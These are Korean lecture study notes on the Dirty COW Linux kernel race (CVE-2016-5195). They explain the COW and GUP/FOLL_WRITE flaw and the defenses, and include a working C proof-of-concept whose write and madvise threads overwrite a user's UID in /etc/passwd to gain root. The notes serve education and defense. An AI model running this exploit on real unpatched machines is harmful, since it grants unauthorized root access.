# 운영체제 보안 — Dirty COW 공격과 방어 (CVE-2016-5195)

## 범위

- OS_Se_11_2026_Dirty COW-fin.pdf (p.24~41)
- Dirty COW 취약점 개요, COW 3단계의 race, 실제 GUP/FOLL_WRITE race, `/etc/passwd` 공격 코드(두 스레드), 공격 결과 해석, 커널 패치와 심층 방어


## 학습 내용

### 1. Dirty COW 취약점 개요 (p.24~25) ★

> **Dirty COW (CVE-2016-5195)** : 리눅스 **커널의 메모리 관리**에 있는 race condition으로, **지역 권한 상승(local privilege escalation)**을 일으킬 수 있는 취약점

| 항목 | 내용 |
|---|---|
| 본질 | **private copy로 가야 할 쓰기가 원본 file-backed page-cache 페이지에 도달** |
| 전제 조건 | 공격자가 대상 시스템에서 **코드를 실행할 수 있어야** 함 (원격이 아닌 **로컬** 권한 상승) |
| 공개 시점 | 2016년 10월 (이미 실제 공격에 사용되던 중 공개) |
| 영향 범위 | 패치 안 된 커널의 리눅스 배포판 + **Android** 기기 |
| 결과 | `/etc/passwd` 같은 **보호된 파일 수정** → **root 권한 획득** |

- 지난 정리(파트 1~2)와 연결 : 이전까지는 root 소유 Set-UID **프로그램**의 취약점이었는데, Dirty COW는 **커널 자체**의 취약점이라 공격자가 자기 프로그램을 자유롭게 짜서 공격할 수 있음.

### 2. 단순화한 모델: COW 3단계의 race (p.26~28) ★★

#### 2-1. COW 쓰기의 3단계 (p.26)

COW로 쓰기를 처리할 때 커널은 세 단계를 수행함.

| 단계 | 동작 |
|---|---|
| **(A)** | 매핑된 메모리의 **복사본 생성** (private COW page) |
| **(B)** | **페이지 테이블 갱신** → 가상 메모리가 새 복사본을 가리키게 |
| **(C)** | **메모리에 쓰기** |

- **이 세 단계는 원자적이지 않음** → 다른 스레드가 중간에 끼어들 수 있음 → race condition.

#### 2-2. 모델의 한계 (중요) (p.26)

- 위 3단계는 **COW 쓰기를 단순화한 모델**임.
- **비원자적 실행 자체가 곧 취약점은 아님.** (원자적이지 않아도 올바른 커널은 안전함)
- 올바른 커널 코드라면 : 재시도(retry) 후 얻은 페이지에 대해 **쓰기 요구 조건을 보존하고 다시 검증**해야 함.
- Dirty COW는 **그 재검증이 잘못된** 경우에 발생.

#### 2-3. madvise가 끼어드는 지점 (p.27~28)

```text
(A) 복사본 생성
(B) 페이지 테이블 → 복사본(②)을 가리킴
    └─[ madvise(MADV_DONTNEED) 끼어듦 ]→ 복사본 매핑 제거, PT가 원본(①)을 다시 가리킴
(C) 페이지를 다시 얻어서 쓰기 → ① (원본 file-backed page)에 써 버림  ✘
```

| 그림의 메모리 | 의미 |
|---|---|
| **Physical Mem ①** | **File-backed page-cache page** (원본 = 파일과 연결된 페이지) |
| **Physical Mem ②** | **Private COW page** (복사본) |

- **핵심 한 줄** : Dirty COW는 **COW의 (b)단계와 (c)단계 사이에 `madvise()`가 실행**될 때 발생.
- 취약한 재시도(vulnerable retry)에서 쓰기 경로가 복사본 ② 대신 **원본 ①을 얻어** 거기에 쓰는 것.

### 3. 실제 커널 내부의 race: GUP와 FOLL_WRITE (p.29)

> 2절은 개념 모델이고, 실제로는 커널의 **GUP(Get User Pages)** 로직에서 일어남.

| 용어 | 의미 |
|---|---|
| **GUP** (Get User Pages) | 프로세스의 가상 주소에 해당하는 **물리 페이지를 얻는** 커널 메커니즘 |
| **FOLL_WRITE** | "이 페이지를 **쓰기용으로** 요청한다"는 내부 조회 요구 플래그 |

**실제 race 순서** (write 스레드 vs madvise 스레드)

| 순서 | 동작 |
|---|---|
| 1 | `/proc/self/mem` 쓰기 경로가 **쓰기용 페이지를 요청** (FOLL_WRITE) |
| 2 | fault 처리로 **private COW page 생성** |
| 3 | 취약한 코드가 **FOLL_WRITE를 지움(clear)** ← 문제의 지점 |
| 4 | 동시에 `MADV_DONTNEED`가 **복사본 매핑을 제거** |
| 5 | GUP가 **쓰기 요구 없이 재시도** → 파일의 **page-cache 페이지**를 얻을 수 있음 |
| 6 | 호출자는 그대로 쓰기 → **file-backed 페이지(원본)가 수정됨** |

> **핵심 오류(Key error)** : "COW가 한 번 끝났으니, 이후의 페이지 조회도 안전할 것"이라고 **잘못 가정**한 것. retry 때 쓰기 요구를 보존하지 않아서 생김.

### 4. 공격 실습 개요 (p.30~32)

#### 4-1. 기본 아이디어 (p.30)

두 스레드를 **서로 경쟁**시킴.

| 스레드 | 역할 |
|---|---|
| **Thread 1 (write)** | 매핑된 메모리에 `write()`로 씀 |
| **Thread 2 (madvise)** | 매핑된 메모리의 **private copy를 버림** (`MADV_DONTNEED`) |

#### 4-2. 실험 환경의 원칙 (p.31) — 안전·재현성

- **격리된 VM** + 취약 커널 + **복구 가능한 스냅샷**에서만 실험.
- 커널 패키지 버전·아키텍처를 **기록**하고, 패치된 커널과 **동작을 비교**.
- 호스트 공유 폴더가 아니라 **VM 자체 파일시스템** 사용.
- **컨테이너는 호스트 커널을 공유**하므로, 이미지를 바꿔도 옛 커널 취약점은 재현되지 않음.

#### 4-3. 대상 파일: `/etc/passwd` (p.32)

```bash
$ cat /etc/passwd | grep testcow
testcow:x:1001:1003:,,,:/home/testcow:/bin/bash
#          ↑ 세 번째 필드 = UID. 이걸 0000으로 바꾸면 root
```

- `/etc/passwd`의 **세 번째 필드가 UID**. root는 0.
- 어떤 계정의 UID를 **0으로 바꾸면**, 그 계정으로 로그인한 세션이 **UID 0(root)로 실행**됨.
- `1001` → `0000`으로 바꾸는 것이 목표 (자릿수를 맞춰 `0000`으로).

**문자열 찾기 API** (`strstr`)
```c
char *strstr(const char *haystack, const char *needle);
// haystack(건초더미)에서 needle(바늘)의 첫 위치를 찾음. 끝의 널 문자는 비교 안 함.
```
→ 매핑된 메모리에서 `testcow:x:1001` 위치를 찾는 데 사용.

### 5. 공격 코드 — main 함수 (p.33)

```c
void *map;

int main(int argc, char *argv[])
{
    pthread_t pth1, pth2;
    struct stat st;
    int file_size;

    // 대상 파일을 읽기 전용으로 open
    int f = open("/etc/passwd", O_RDONLY);

    // MAP_PRIVATE로 COW 메모리에 매핑
    fstat(f, &st);
    file_size = st.st_size;
    map = mmap(NULL, file_size, PROT_READ, MAP_PRIVATE, f, 0);

    // 바꿀 위치 찾기
    char *position = strstr(map, "testcow:x:1001");   // ①

    // 두 스레드로 공격
    pthread_create(&pth1, NULL, madviseThread, (void *) file_size);  // ②
    pthread_create(&pth2, NULL, writeThread, position);              // ③

    pthread_join(pth1, NULL);
    pthread_join(pth2, NULL);
    return 0;
}
```

| 포인트 | 설명 |
|---|---|
| 읽기 전용 open | `/etc/passwd`에 쓰기 권한이 없어도 됨 (MAP_PRIVATE라서) |
| `strstr` | 매핑 메모리에서 `testcow:x:1001`의 **주소(position)**를 찾음 |
| 두 스레드 | madvise 스레드 + write 스레드 |

**코드 전제(Code Assumptions)** — 안전하게 짜려면
- 매핑된 파일은 **널로 끝나는 문자열이 아닐 수 있음** → 검색은 **파일 범위 안**에서만.
- 시스템 콜·스레드 생성 **결과를 확인**.
- 파일 크기·스레드 인자에 **적절한 타입** 사용.
- madvise 스레드가 private 매핑을 제거하면, 이후 조회가 **file-backed 페이지를 다시 얻을 수 있음** (이게 공격의 틈).

### 6. 공격 코드 — 두 스레드 (p.34) ★★

```c
void *writeThread(void *arg) {
    char *content = "testcow:x:0000";   // 바꿔 넣을 내용
    off_t offset = (off_t) arg;         // position

    int f = open("/proc/self/mem", O_RDWR);   // 커널 경유 쓰기 경로
    while (1) {
        // 파일 포인터를 해당 위치로 이동
        lseek(f, offset, SEEK_SET);
        // 메모리에 쓰기  → 여기서 COW 발생
        write(f, content, strlen(content));
    }
}

void *madviseThread(void *arg) {
    int file_size = (int) arg;
    while (1) {
        madvise(map, file_size, MADV_DONTNEED);  // 복사본을 버려 PT를 원본으로 되돌림
    }
}
```

| 스레드 | 하는 일 |
|---|---|
| **write 스레드** | 메모리의 `testcow:x:1001`을 `testcow:x:0000`으로 **바꾸는 쓰기를 무한 반복**. `/proc/self/mem`으로 써서 COW를 유발 |
| **madvise 스레드** | private copy를 **무한히 버려서** 페이지 테이블이 **원본 매핑을 다시 가리키게** 함 |

- 두 `while(1)`이 동시에 돌면서, write의 (b)~(c) 사이에 madvise가 끼어드는 순간을 **확률적으로** 노림.
- 성공하면 쓰기가 **원본 page-cache 페이지**(= `/etc/passwd`와 연결)에 들어감.

### 7. 공격 결과 해석 (p.35)

- 공격 성공 시 `/etc/passwd`의 `testcow` 줄의 UID가 `0000`으로 바뀜 → 그 계정으로 로그인하면 **root 권한** 세션.

**결과를 신중히 해석할 것** (중요)
- 새 셸의 권한은 **`id` 명령으로 확인**해야 함. **셸 프롬프트만으로는 증거가 안 됨.**
- **공격이 실패했다고 해서 커널이 패치되었다는 증거도 아님** (타이밍 문제일 수 있음).

### 8. 방어 (p.36~40) ★

#### 8-1. 근본 방어: 커널 패치 (p.36)

> **커널 패치가 유일한 근본 해결책.** CVE-2016-5195을 고친 **벤더 제공 커널 업데이트** 설치.

- **패치 원리** : retry를 거쳐도 **쓰기 의도(write intent)를 보존**하고, 반환된 페이지가 쓰기에 **적합한지 검증**.
- (강의 노트: 원자적 실행 — 락이나 세마포어로 (b)~(c) 사이를 보호하는 방향.)
- 배포판 커널은 upstream 버전을 안 바꾸고도 **백포트 패치**를 포함할 수 있음 → 실제 **실행 중인 커널**이 패치됐는지 확인해야 함.
- **심층 방어는 노출·피해를 줄일 뿐, 커널 race 자체를 고치지는 못함.**

#### 8-2. 심층 방어(Defense-in-Depth) (p.37~39)

| # | 수단 | 핵심 / 한계 |
|---|---|---|
| 1 | **SELinux / AppArmor** 정책 | 제한된 프로세스의 파일·인터페이스 접근을 제약. LSM을 켠다고 Dirty COW가 저절로 막히는 건 아님 |
| 2 | **검증된 커널 하드닝** | 벤더 문서 기반 설정으로 불필요한 노출 축소. 일반적 sysctl 튜닝은 패치 대체 불가 |
| 3 | **라이브 패치(Live Patch)** | **재부팅 없이** 패치 적용해 수정까지의 지연 단축. 적용 성공 여부 확인 필요 |
| 4 | **네임스페이스/컨테이너** | 자원 가시성만 제한. **컨테이너는 호스트 커널 공유** → 취약 커널은 그대로 |
| 5 | **배포·패치 검증 자동화** | IaC(Terraform 등)로 패치된 이미지 선택·적용, 커널 패치 상태를 별도 검증 |
| 6 | **eBPF 기반 모니터링** | 프로세스 메모리 접근 + **반복되는 MADV_DONTNEED**를 상관분석해 탐지. 탐지일 뿐 취약점 제거는 아님 |

- 공통 주의 : 위 수단들은 모두 **보조 역할**이고 **한계가 분명함**. 근본은 커널 수정.

#### 8-3. 요약 (p.40)

- COW는 **private 수정이 공유 원본에 영향을 주지 않도록** 보장해야 하는데, Dirty COW는 커널의 **페이지 조회·재시도 로직의 race**로 이 보장을 깨뜨림.
- 권한은 **파일 권한 / 매핑 권한 / PTE 권한**이 서로 다른 계층에서 작동함 — Dirty COW는 이 계층들을 우회함.
- **근본 해결 = 커널 취약점 수정.** 격리·탐지·운영 통제는 각기 다른 보조 역할과 한계를 가짐.

## 핵심 정리

| 질문 | 답 |
|---|---|
| Dirty COW의 CVE 번호 | **CVE-2016-5195** |
| 원격 공격인가? | 아님. **로컬 권한 상승** (공격자가 코드를 실행할 수 있어야 함) |
| COW 쓰기 3단계 | (A) 복사 → (B) 페이지 테이블 갱신 → (C) 쓰기 |
| madvise가 끼어드는 지점 | **(B)와 (C) 사이** |
| 끼어들면 쓰기가 가는 곳 | 복사본 ②가 아니라 **원본 file-backed 페이지 ①** |
| 실제 커널 메커니즘 | **GUP** + **FOLL_WRITE** 플래그 |
| 핵심 오류 | retry 시 **쓰기 의도를 보존·재검증하지 않음** |
| 공격의 두 스레드 | write 스레드(`/proc/self/mem`로 쓰기) + madvise 스레드(복사본 버림), 둘 다 `while(1)` |
| `/etc/passwd` 공격 목표 | `testcow`의 UID를 **1001 → 0000**(root) |
| 결과 확인 방법 | **`id` 명령** (프롬프트만으로는 불충분) |
| 근본 방어 | **커널 패치** (쓰기 의도 보존 + 반환 페이지 검증) |
| 컨테이너로 막히나? | 아님. **호스트 커널 공유** |
| 심층 방어 수단 | SELinux/AppArmor, 커널 하드닝, 라이브 패치, 네임스페이스, 배포 자동화, eBPF 탐지 (모두 보조) |
